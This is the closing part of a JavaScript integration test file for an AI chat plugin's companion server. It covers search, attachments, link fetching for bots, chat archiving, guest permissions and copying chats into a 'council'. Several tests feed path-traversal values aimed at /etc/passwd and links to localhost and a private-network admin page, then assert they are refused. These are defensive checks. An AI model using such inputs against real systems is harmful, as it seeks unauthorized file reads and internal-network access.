      assert.ok(file.hit.length <= 160);
      const chat = (await GET(lb, '/lasso?q=' + encodeURIComponent('load factor'))).json.results
        .find(x => x.kind === 'chat');
      assert.ok(chat, 'the council chat');
      assert.equal(chat.id, 'sess-load');
      assert.deepEqual(r.json.attached, [], 'and nothing is attached by searching');
    });

    await test('a search that matches nothing is an empty list, not an error', async () => {
      const r = await GET(lb, '/lasso?q=zzzqqq');
      assert.equal(r.status, 200);
      assert.deepEqual(r.json.results, []);
    });

    await test('a PATH is not a search: it comes back as the one file it names', async () => {
      const f = path.join(lFolder, 'sleeper-economics.md');
      const r = await GET(lb, '/lasso?q=' + encodeURIComponent(f));
      assert.equal(r.json.path, f);
      assert.equal(r.json.results.length, 1);
      assert.equal(r.json.results[0].kind, 'file');
      // …and a path that is a trick, or is not a file, says so on the card
      // rather than 500ing: the reader mistyped, and that is not an error
      const bad = await GET(lb, '/lasso?q=' + encodeURIComponent('/tmp/../etc/passwd'));
      assert.match(bad.json.error, /not allowed/);
      assert.deepEqual(bad.json.results, []);
      const gone = await GET(lb, '/lasso?q=' + encodeURIComponent('/no/such/paper.pdf'));
      assert.match(gone.json.error, /no such file/);
    });

    await test('POST /attach writes a digest and puts it on the record', async () => {
      const r = await POST(lb, '/attach', { url: PAGE1, kind: 'chat', id: 'sess-load' });
      assert.equal(r.status, 200);
      const a = r.json.attachment;
      assert.equal(a.kind, 'chat');
      assert.equal(a.title, 'Load factors on the Vienna run');
      assert.ok(a.path.includes(path.join('.botference', 'plugin', 'attachments')));
      const md = fs.readFileSync(a.path, 'utf8');
      assert.match(md, /# Load factors on the Vienna run/);
      assert.match(md, /- project: Sleeper economics/);
      assert.match(md, /the math only works above seventy/);
      assert.match(a.summary, /A council chat/);
      const page = (await GET(lb, '/page?url=' + encodeURIComponent(PAGE1))).json;
      assert.equal(page.attachments.length, 1);
    });

    await test('the turn names the attachment by PATH, and says to read it', async () => {
      const t = await POST(lb, '/reply',
        { url: PAGE1, thread_id: '__page__', text: '@claude is that right?' });
      assert.equal(t.status, 200);
      await waitFor(() => fs.existsSync(lLog) && inputs(lLog).some(x => /Attached for this chat/.test(x)),
        'the envelope to carry the attachment block');
      const sent = inputs(lLog).find(x => /Attached for this chat/.test(x));
      const att = (await GET(lb, '/page?url=' + encodeURIComponent(PAGE1))).json.attachments[0];
      assert.ok(sent.includes(att.path), 'the PATH is what rides the turn');
      assert.match(sent, /read with your file tool when relevant, never inline them back/);
      assert.match(sent, /Load factors on the Vienna run \(chat\)/);
      assert.ok(!sent.includes('the math only works above seventy'),
        'and the digest’s CONTENTS never ride the turn');
    });

    await test('POST /detach takes it off, and the next turn stops naming it', async () => {
      const att = (await GET(lb, '/page?url=' + encodeURIComponent(PAGE1))).json.attachments[0];
      const r = await POST(lb, '/detach', { url: PAGE1, path: att.path });
      assert.equal(r.status, 200);
      assert.deepEqual(r.json.attachments, []);
      assert.ok(!fs.existsSync(att.path), 'our digest goes with it');
      assert.ok(fs.existsSync(path.join(cRoot, 'work', 'sessions', 'sess-load.json')),
        'the reader’s own chat file does not');
      const page = (await GET(lb, '/page?url=' + encodeURIComponent(PAGE1))).json;
      assert.ok(!('attachments' in page), 'absent, not empty');
      const before = inputs(lLog).length;
      await POST(lb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude and now?' });
      await waitFor(() => inputs(lLog).length > before, 'the next turn');
      assert.ok(!inputs(lLog).slice(before).some(x => /Attached for this chat/.test(x)));
    });

    // --- a LINK the reader pasted ---------------------------------------
    //
    // Two things only a real server can show: that `/lasso <url>` fetches
    // instead of searching, and that a link pasted into an ordinary message
    // reaches the bots as a FILE without anybody granting a host. The far end
    // is a one-route http server on loopback, which is not on the bots'
    // allow-list — exactly the case this exists for.
    const origin = http.createServer((req, res) => {
      if (req.url === '/refused') { res.writeHead(403).end('no'); return; }
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end('<html><head><title>Rockets, part 1</title><script>var x=1</script></head>'
        + '<body><article><p>The first stage is the whole argument.</p></article></body></html>');
    });
    await new Promise(r => origin.listen(0, '127.0.0.1', r));
    fs.writeFileSync(FAKE_WEB_PORT_FILE, String(origin.address().port));
    const ORIGIN = 'http://rockets.web.test';
    let originHits = 0;
    origin.on('request', () => { originHits++; });

    await test('GET /lasso with a URL fetches the page instead of searching for it', async () => {
      const r = await GET(lb, '/lasso?q=' + encodeURIComponent(`${ORIGIN}/rockets-1`)
        + '&url=' + encodeURIComponent(PAGE1));
      assert.equal(r.status, 200);
      assert.equal(r.json.results.length, 1);
      const chip = r.json.results[0];
      assert.equal(chip.kind, 'web');
      assert.equal(chip.title, 'Rockets, part 1');
      assert.match(chip.hit, /first stage is the whole argument/);
      assert.equal(r.json.head, 'lasso · fetched “Rockets, part 1” (rockets.web.test)');
      // and it is attachable on the spot, with no second trip over the wire
      const a = await POST(lb, '/attach', { url: PAGE1, kind: 'web', id: chip.id });
      assert.equal(a.status, 200);
      assert.equal(a.json.attachment.kind, 'web');
      assert.match(fs.readFileSync(a.json.attachment.path, 'utf8'),
        /first stage is the whole argument/);
      await POST(lb, '/detach', { url: PAGE1, path: a.json.attachment.path });
    });

    await test('GET /lasso with a URL AND a question is still a URL lasso, words kept as rest',
      async () => {
        const r = await GET(lb, '/lasso?q=' + encodeURIComponent(
          `${ORIGIN}/rockets-1 Can you see the page? Does it have callout boxes?`)
          + '&url=' + encodeURIComponent(PAGE1));
        assert.equal(r.status, 200);
        assert.equal(r.json.results.length, 1, 'one chip, not a word search');
        assert.equal(r.json.results[0].kind, 'web');
        assert.equal(r.json.head, 'lasso · fetched “Rockets, part 1” (rockets.web.test)');
        assert.equal(r.json.rest, 'Can you see the page? Does it have callout boxes?');
      });

    await test('…and a link that refuses us is a chip that says so, with the header', async () => {
      const r = await GET(lb, '/lasso?q=' + encodeURIComponent(`${ORIGIN}/refused`));
      assert.equal(r.status, 200);
      assert.equal(r.json.results.length, 1, 'never an empty result');
      assert.equal(r.json.results[0].failed, true);
      assert.match(r.json.head, /^lasso · could not fetch: HTTP 403 — rockets\.web\.test$/);
      assert.match(r.json.results[0].hit, /open it in the browser with the plugin once/);
    });

    await test('a link to this computer is never fetched, by the lasso or for a turn', async () => {
      const port = origin.address().port;
      const hits = originHits;
      const r = await GET(lb, '/lasso?q=' + encodeURIComponent(`http://127.0.0.1:${port}/rockets-1`));
      assert.equal(r.json.results[0].failed, true);
      assert.match(r.json.head, /could not fetch: that address is on this computer or its private network/);
      const before = inputs(lLog).length;
      await POST(lb, '/reply', { url: PAGE1, thread_id: '__page__',
        text: `@claude read http://localhost:${port}/rockets-1 and http://192.168.1.1/admin` });
      await waitFor(() => inputs(lLog).length > before, 'the turn');
      const sent = inputs(lLog).slice(before).join('\n');
      assert.match(sent, /could not fetch it either \(could not fetch: that address is on this computer/);
      assert.ok(!sent.includes('Fetched for THIS message only'), 'nothing attached');
      assert.equal(originHits, hits, 'and the loopback server was never asked');
    });

    await test('a link pasted into a turn is fetched FOR the bots, who were never granted it',
      async () => {
        const before = inputs(lLog).length;
        const r = await POST(lb, '/reply', { url: PAGE1, thread_id: '__page__',
          text: `@claude what do you make of ${ORIGIN}/rockets-1 ?` });
        assert.equal(r.status, 200);
        await waitFor(() => inputs(lLog).slice(before)
          .some(x => /is not on the bots' allow-list/.test(x)), 'the turn to carry the line');
        const sent = inputs(lLog).slice(before)
          .find(x => /is not on the bots' allow-list/.test(x));
        assert.match(sent,
          /The link rockets\.web\.test is not on the bots' allow-list; the companion will fetch it for them\./);
        assert.match(sent, /Fetched for THIS message only/);
        assert.match(sent, /Rockets, part 1 \(web\) — /);
        // the PATH rides the turn and the page's words do not
        const m = /— (\S+\.md) —/.exec(sent);
        assert.ok(m, 'a digest path on the line');
        assert.match(fs.readFileSync(m[1], 'utf8'), /first stage is the whole argument/);
        assert.ok(!sent.includes('The first stage is the whole argument'),
          'the digest’s contents never ride the turn');
        // …and nothing was recorded on the page: a link pasted once is not a
        // standing fact about it
        const page = (await GET(lb, '/page?url=' + encodeURIComponent(PAGE1))).json;
        assert.ok(!(page.attachments || []).some(x => x.kind === 'web'));
      });

    await test('a turn with no link in it carries no fetch line at all', async () => {
      const before = inputs(lLog).length;
      await POST(lb, '/reply', { url: PAGE1, thread_id: '__page__', text: '@claude and what about the rest of it?' });
      await waitFor(() => inputs(lLog).length > before, 'the next turn');
      assert.ok(!inputs(lLog).slice(before).some(x => /allow-list/.test(x)));
    });

    await test('the three doors refuse a bad ask rather than half-doing it', async () => {
      assert.equal((await POST(lb, '/attach', { url: 'https://nope.test/x', kind: 'chat', id: 'sess-load' })).status, 404);
      assert.equal((await POST(lb, '/attach', { url: PAGE1, kind: 'chat', id: 'nope' })).status, 400);
      assert.equal((await POST(lb, '/attach', { url: PAGE1, kind: 'file', id: '../../etc/passwd' })).status, 400);
      assert.equal((await POST(lb, '/detach', { url: PAGE1, path: '/tmp/nothing.md' })).status, 400);
    });

    origin.close();
    l.proc.kill();
  }

  // --- a fresh chat on ANY page, keeping the comments --------------------
  //
  // Until this existed the only reset for a page chat that had gone wrong was
  // deleting the page, which deleted the reader's comments with it. So the
  // thing every one of these asserts, in one form or another, is that the
  // threads come through untouched.
  {
    const NEWCHAT = 'https://ledger.test/2026/a-fresh-start';
    const NCPDF = 'bfp-pdf://text/' + 'a'.repeat(64);
    const rec = async u => (await GET(base, `/page?url=${encodeURIComponent(u)}`)).json;
    const say = (u, text) => POST(base, '/reply', { url: u, thread_id: '__page__', text });

    await POST(base, '/page', { url: NEWCHAT, title: 'A Fresh Start', site: 'ledger.test' });
    await POST(base, '/thread', { url: NEWCHAT, quote: 'the walk back to the tram stop',
      msg: { text: 'a comment that must survive every reset below' } });
    await say(NEWCHAT, 'the first chat, which went wrong');

    await test('POST /page-chat-new sets an ordinary page\u2019s chat aside and keeps the comments', async () => {
      const before = await rec(NEWCHAT);
      assert.equal(before.page_chat.length, 1);
      assert.equal(before.threads.length, 1);
      const r = await POST(base, '/page-chat-new', { url: NEWCHAT });
      assert.equal(r.status, 200);
      assert.equal(r.json.archived, 1);
      const after = await rec(NEWCHAT);
      assert.equal(after.session_id, null, 'standing in no chat, which is what plans /new');
      assert.deepEqual(after.page_chat, [], 'the pane is empty');
      assert.equal(after.threads.length, 1, 'the comment is untouched');
      assert.equal(after.threads[0].msgs.length, 1);
      // GET /page carries the names and dates, never the transcripts
      assert.equal(after.chat_archive.length, 1);
      assert.equal(after.chat_archive[0].count, 1);
      assert.equal(after.chat_archive[0].index, 0);
      assert.ok(!after.chat_archive[0].msgs, 'and not ten past conversations on every load');
      assert.match(after.chat_archive[0].first, /the first chat, which went wrong/);
    });

    await test('GET /page-chat-archive lists them without their messages', async () => {
      const r = await GET(base, `/page-chat-archive?url=${encodeURIComponent(NEWCHAT)}`);
      assert.equal(r.status, 200);
      assert.equal(r.json.archive.length, 1);
      assert.ok(!('msgs' in r.json.archive[0]));
      assert.equal(typeof r.json.archive[0].archived_at, 'string');
    });

    await test('POST /page-chat-open brings one back, and files the one it replaces', async () => {
      await say(NEWCHAT, 'the second chat, which is fine');
      assert.equal((await rec(NEWCHAT)).page_chat.length, 1);
      const r = await POST(base, '/page-chat-open', { url: NEWCHAT, index: 0 });
      assert.equal(r.status, 200);
      const back = await rec(NEWCHAT);
      assert.equal(back.page_chat.length, 1);
      assert.match(back.page_chat[0].text, /the first chat, which went wrong/);
      // the SWAP: opening one is never a way of losing the other
      assert.equal(back.chat_archive.length, 1);
      assert.match(back.chat_archive[0].first, /the second chat, which is fine/);
      assert.equal(back.threads.length, 1, 'and still nothing happened to the comments');
    });

    await test('an index that is not there is a 404, not a wiped chat', async () => {
      assert.equal((await POST(base, '/page-chat-open', { url: NEWCHAT, index: 9 })).status, 404);
      assert.equal((await POST(base, '/page-chat-open', { url: NEWCHAT, index: -1 })).status, 404);
      assert.equal((await rec(NEWCHAT)).page_chat.length, 1, 'the chat is where it was');
    });

    await test('the archive keeps the last ten, oldest dropped', async () => {
      for (let i = 0; i < 12; i++) {
        await say(NEWCHAT, `chat number ${i}`);
        await POST(base, '/page-chat-new', { url: NEWCHAT });
      }
      const a = (await rec(NEWCHAT)).chat_archive;
      assert.equal(a.length, 10);
      assert.match(a[9].first, /chat number 11/, 'newest last');
      assert.match(a[0].first, /chat number 2/, 'and the oldest have fallen off the front');
      assert.deepEqual(a.map(x => x.index), [0, 1, 2, 3, 4, 5, 6, 7, 8, 9],
        'the indices are the ones POST /page-chat-open takes');
      assert.equal((await rec(NEWCHAT)).threads.length, 1);
    });

    await test('a PDF is a page like any other here', async () => {
      await POST(base, '/page', { url: NCPDF, title: 'a manuscript', site: 'local pdf', kind: 'pdf' });
      await say(NCPDF, 'what is this paper claiming?');
      assert.equal((await POST(base, '/page-chat-new', { url: NCPDF })).json.archived, 1);
      const after = await rec(NCPDF);
      assert.equal(after.session_id, null);
      assert.deepEqual(after.page_chat, []);
    });

    await test('a page the companion has never heard of is a 404', async () => {
      const gone = 'https://ledger.test/2026/never-visited';
      assert.equal((await POST(base, '/page-chat-new', { url: gone })).status, 404);
      assert.equal((await POST(base, '/page-chat-open', { url: gone, index: 0 })).status, 404);
      assert.equal((await GET(base, `/page-chat-archive?url=${encodeURIComponent(gone)}`)).status, 404);
      assert.equal((await POST(base, '/page-chat-new', {})).status, 400);
    });

    await test('a page whose chat is already empty is not filled with blanks', async () => {
      const EMPTY = 'https://ledger.test/2026/nothing-said-here';
      await POST(base, '/page', { url: EMPTY, title: 'Nothing Said', site: 'ledger.test' });
      assert.equal((await POST(base, '/page-chat-new', { url: EMPTY })).json.archived, 0);
      assert.ok(!(await rec(EMPTY)).chat_archive);
    });
  }

  // …and every one of the three is the OWNER's. A page's past conversations
  // are the reader's, and a guest who could set one aside could take a chat
  // away from the person whose machine it is.
  {
    const nRoot = tmpRoot('newchat-guest');
    fs.mkdirSync(path.join(nRoot, '.botference', 'plugin'), { recursive: true });
    const ns = await startServer({
      root: nRoot, args: ['--hosted', '--no-agents'], env: { PLUGIN_PASSWORD: 'guest-pw' },
    });
    const REMOTE2 = { host: 'discuss.botference.com' };
    await POST(ns.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    await test('a guest may not start, list or open a page\u2019s chats', async () => {
      const jar = cookieJar(await FORM(ns.base, '/auth',
        { handle: 'visitor', password: 'guest-pw', next: '/pages' }, REMOTE2));
      const h = { ...REMOTE2, cookie: jar };
      assert.equal((await POST(ns.base, '/page-chat-new', { url: PAGE1 }, h)).status, 403);
      assert.equal((await POST(ns.base, '/page-chat-open', { url: PAGE1, index: 0 }, h)).status, 403);
      assert.equal((await GET(ns.base, `/page-chat-archive?url=${encodeURIComponent(PAGE1)}`, h)).status, 403);
      // …and the owner, on localhost, still can
      assert.equal((await POST(ns.base, '/page-chat-new', { url: PAGE1 })).status, 200);
    });
    ns.proc.kill();
  }

  // --- lasso is the OWNER's: a guest may not search their machine --------
  {
    const gRoot = tmpRoot('lasso-guest');
    fs.mkdirSync(path.join(gRoot, '.botference', 'plugin'), { recursive: true });
    const gs = await startServer({
      root: gRoot, args: ['--hosted', '--no-agents'], env: { PLUGIN_PASSWORD: 'guest-pw' },
    });
    const gbase = gs.base;
    const REMOTE = { host: 'discuss.botference.com' };
    await POST(gbase, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    await test('a guest may not search, attach or detach', async () => {
      const jar = cookieJar(await FORM(gbase, '/auth',
        { handle: 'visitor', password: 'guest-pw', next: '/pages' }, REMOTE));
      const h = { ...REMOTE, cookie: jar };
      assert.equal((await GET(gbase, '/lasso?q=night', h)).status, 403);
      assert.equal((await POST(gbase, '/attach', { url: PAGE1, kind: 'chat', id: 'x' }, h)).status, 403);
      assert.equal((await POST(gbase, '/detach', { url: PAGE1, path: '/x' }, h)).status, 403);
      // …and localhost, which is the owner, still can
      assert.equal((await GET(gbase, '/lasso?q=night')).status, 200);
    });
    gs.proc.kill();
  }

  // --- continue in council: the page's conversation, copied across ---------
  //
  // A page chat lives in the companion's workspace and never shows up in the
  // council. POST /continue-in-council copies it — chat AND margin comments —
  // into a confirmed council as a new chat of the reader's own, and answers
  // with the council web link. What every assert below comes back to: the
  // council gets a clean, resumable chat, and the PAGE loses nothing.
  {
    const cRoot = tmpRoot('council-copy');
    fs.mkdirSync(path.join(cRoot, '.botference', 'plugin'), { recursive: true });
    // a council laid out as botference lays one out (project.json + work/ +
    // projects/), with one project in its portfolio
    const council = tmpRoot('council-target');
    fs.writeFileSync(path.join(council, 'project.json'), JSON.stringify({ version: 1 }));
    fs.mkdirSync(path.join(council, 'work'), { recursive: true });
    fs.mkdirSync(path.join(council, 'projects', 'blog-ideas'), { recursive: true });
    fs.writeFileSync(path.join(council, 'projects', 'portfolio.json'), JSON.stringify({
      version: 1, projects: [{ id: 'blog-ideas', title: 'Blog Ideas', status: 'active', priority: 1, root: 'projects/blog-ideas' }],
    }));
    const cs = await startServer({ root: cRoot, args: ['--no-agents'] });
    const cb = cs.base;
    const COPYPAGE = 'https://essays.test/do-not-conquer';
    const rec = async u => (await GET(cb, `/page?url=${encodeURIComponent(u)}`)).json;
    // whichever sessions dir the council resolves to (core/paths.py decides)
    const sessionFiles = () => ['sessions', path.join('work', 'sessions')]
      .map(d => path.join(council, d))
      .filter(d => fs.existsSync(d))
      .flatMap(d => fs.readdirSync(d).filter(f => /^[\w-]+\.json$/.test(f)).map(f => path.join(d, f)));
    const sessionOf = sid => JSON.parse(fs.readFileSync(sessionFiles().find(f => f.endsWith(`${sid}.json`)), 'utf8'));

    await POST(cb, '/page', { url: COPYPAGE, title: 'Do not conquer what you cannot defend', site: 'essays.test' });

    await test('continue-in-council: nothing to carry, no council — both say so', async () => {
      const empty = await POST(cb, '/continue-in-council', { url: COPYPAGE });
      assert.equal(empty.status, 400);
      assert.match(empty.json.error, /no council has been confirmed/);
      assert.equal((await POST(cb, '/continue-in-council', { url: 'https://essays.test/never' })).status, 404);
      assert.equal((await POST(cb, '/continue-in-council', {})).status, 400);
    });

    await POST(cb, '/council-root', { root: council, confirm: true });
    await POST(cb, '/thread', { url: COPYPAGE, quote: 'the walk back to the tram stop',
      msg: { text: 'a conquistador is not a creator' } });
    await POST(cb, '/reply', { url: COPYPAGE, thread_id: '__page__', text: 'but what was conquered?' });

    let first;
    await test('continue-in-council copies the chat and the comments into the council, unfiled', async () => {
      const r = await POST(cb, '/continue-in-council', { url: COPYPAGE });
      assert.equal(r.status, 200, JSON.stringify(r.json));
      first = r.json;
      assert.equal(first.reused, false);
      assert.match(first.session_id, /^[0-9a-f-]{36}$/);
      assert.equal(first.url, `http://localhost:4187/#/chat/${first.session_id}`);
      assert.equal(first.project_id, '', 'a page filed nowhere lands in the Inbox');
      const s = sessionOf(first.session_id);
      assert.equal(s.title, 'Do not conquer what you cannot defend');
      // provenance first, then the comments, then the chat in council speakers
      assert.equal(s.transcript[0].speaker, 'system');
      assert.match(s.transcript[0].text, /Carried over from Discuss/);
      assert.ok(s.transcript[0].text.includes(COPYPAGE), 'the source address travels with it');
      assert.equal(s.transcript[1].speaker, 'system');
      assert.match(s.transcript[1].text, /margin comments/);
      assert.match(s.transcript[1].text, /the walk back to the tram stop/);
      assert.match(s.transcript[1].text, /a conquistador is not a creator/);
      assert.deepEqual(s.transcript.slice(2).map(e => [e.speaker, e.text]), [['user', 'but what was conquered?']]);
      assert.equal(s.room_history.length, s.transcript.length, 'and the council UI has it to show');
      // a fresh pair of bots, owed the whole conversation — and no plugin
      // system prompt riding along to tell them they are writing margin notes
      assert.deepEqual(s.models_initialized, []);
      assert.ok(!('system_prompt' in s));
      assert.deepEqual(s.last_seen, {});
    });

    await test('the page keeps its chat and comments, and a receipt', async () => {
      const p = await rec(COPYPAGE);
      assert.equal(p.page_chat.length, 1);
      assert.equal(p.threads.length, 1);
      assert.equal(p.council_copies.length, 1);
      assert.equal(p.council_copies[0].session_id, first.session_id);
      assert.equal(p.council_copies[0].url, first.url);
    });

    await test('a second click with nothing new hands back the same council chat', async () => {
      const before = sessionFiles().length;
      const r = await POST(cb, '/continue-in-council', { url: COPYPAGE });
      assert.equal(r.status, 200);
      assert.equal(r.json.reused, true);
      assert.equal(r.json.session_id, first.session_id);
      assert.equal(sessionFiles().length, before, 'no second chat in the council');
    });

    await test('something new said, or fresh asked for, makes a new copy', async () => {
      await POST(cb, '/reply', { url: COPYPAGE, thread_id: '__page__', text: 'building is not conquering' });
      const r = await POST(cb, '/continue-in-council', { url: COPYPAGE });
      assert.equal(r.json.reused, false);
      assert.notEqual(r.json.session_id, first.session_id);
      assert.equal(sessionOf(r.json.session_id).transcript.slice(-1)[0].text, 'building is not conquering');
      const f = await POST(cb, '/continue-in-council', { url: COPYPAGE, fresh: true });
      assert.equal(f.json.reused, false);
      assert.notEqual(f.json.session_id, r.json.session_id);
      assert.equal((await rec(COPYPAGE)).council_copies.length, 3);
    });

    await test('a page filed in one project of that council goes into that project', async () => {
      const filed = await POST(cb, '/page-projects', { url: COPYPAGE, root: council, id: 'blog-ideas' });
      assert.equal(filed.status, 200, JSON.stringify(filed.json));
      const r = await POST(cb, '/continue-in-council', { url: COPYPAGE, fresh: true });
      assert.equal(r.status, 200);
      assert.equal(r.json.project_id, 'blog-ideas');
      assert.equal(r.json.project_title, 'Blog Ideas');
      assert.equal(sessionOf(r.json.session_id).project_id, 'blog-ideas');
      const idx = JSON.parse(fs.readFileSync(path.join(council, 'projects', 'session-index.json'), 'utf8'));
      assert.ok(idx.sessions.some(x => x.session_id === r.json.session_id && x.project === 'blog-ideas'),
        'and the project index files it there');
      // …unless the caller says otherwise, and a project that is not there is refused
      const inbox = await POST(cb, '/continue-in-council', { url: COPYPAGE, fresh: true, project_id: '' });
      assert.equal(inbox.json.project_id, '');
      const bad = await POST(cb, '/continue-in-council', { url: COPYPAGE, fresh: true, project_id: 'nope' });
      assert.equal(bad.status, 400);
      assert.match(bad.json.error, /no project 'nope'/);
    });

    await test('a council nobody confirmed is not somewhere a chat gets written', async () => {
      const other = tmpRoot('council-unvouched');
      const r = await POST(cb, '/continue-in-council', { url: COPYPAGE, root: other });
      assert.equal(r.status, 400);
      assert.match(r.json.error, /not a council you have confirmed/);
    });
    cs.proc.kill();

    // owner-only: it writes into the reader's council
    const hRoot = tmpRoot('council-copy-guest');
    fs.mkdirSync(path.join(hRoot, '.botference', 'plugin'), { recursive: true });
    const hs = await startServer({ root: hRoot, args: ['--hosted', '--no-agents'], env: { PLUGIN_PASSWORD: 'guest-pw' } });
    await POST(hs.base, '/page', { url: COPYPAGE, title: 'x', site: 'essays.test' });
    await test('a guest may not copy a page’s chat into the council', async () => {
      const REMOTE3 = { host: 'discuss.botference.com' };
      const jar = cookieJar(await FORM(hs.base, '/auth',
        { handle: 'visitor', password: 'guest-pw', next: '/pages' }, REMOTE3));
      assert.equal((await POST(hs.base, '/continue-in-council', { url: COPYPAGE }, { ...REMOTE3, cookie: jar })).status, 403);
    });
    hs.proc.kill();
  }

  stream.close();
  cleanup();
  console.log(`\n${passed()} passed, ${failures().length} failed`);
  if (failures().length) { console.log(`failed: ${failures().join(', ')}`); process.exit(1); }
}

main().catch(e => {
  console.error(e);
  for (const p of spawned) { try { p.kill(); } catch { } }
  process.exit(1);
});
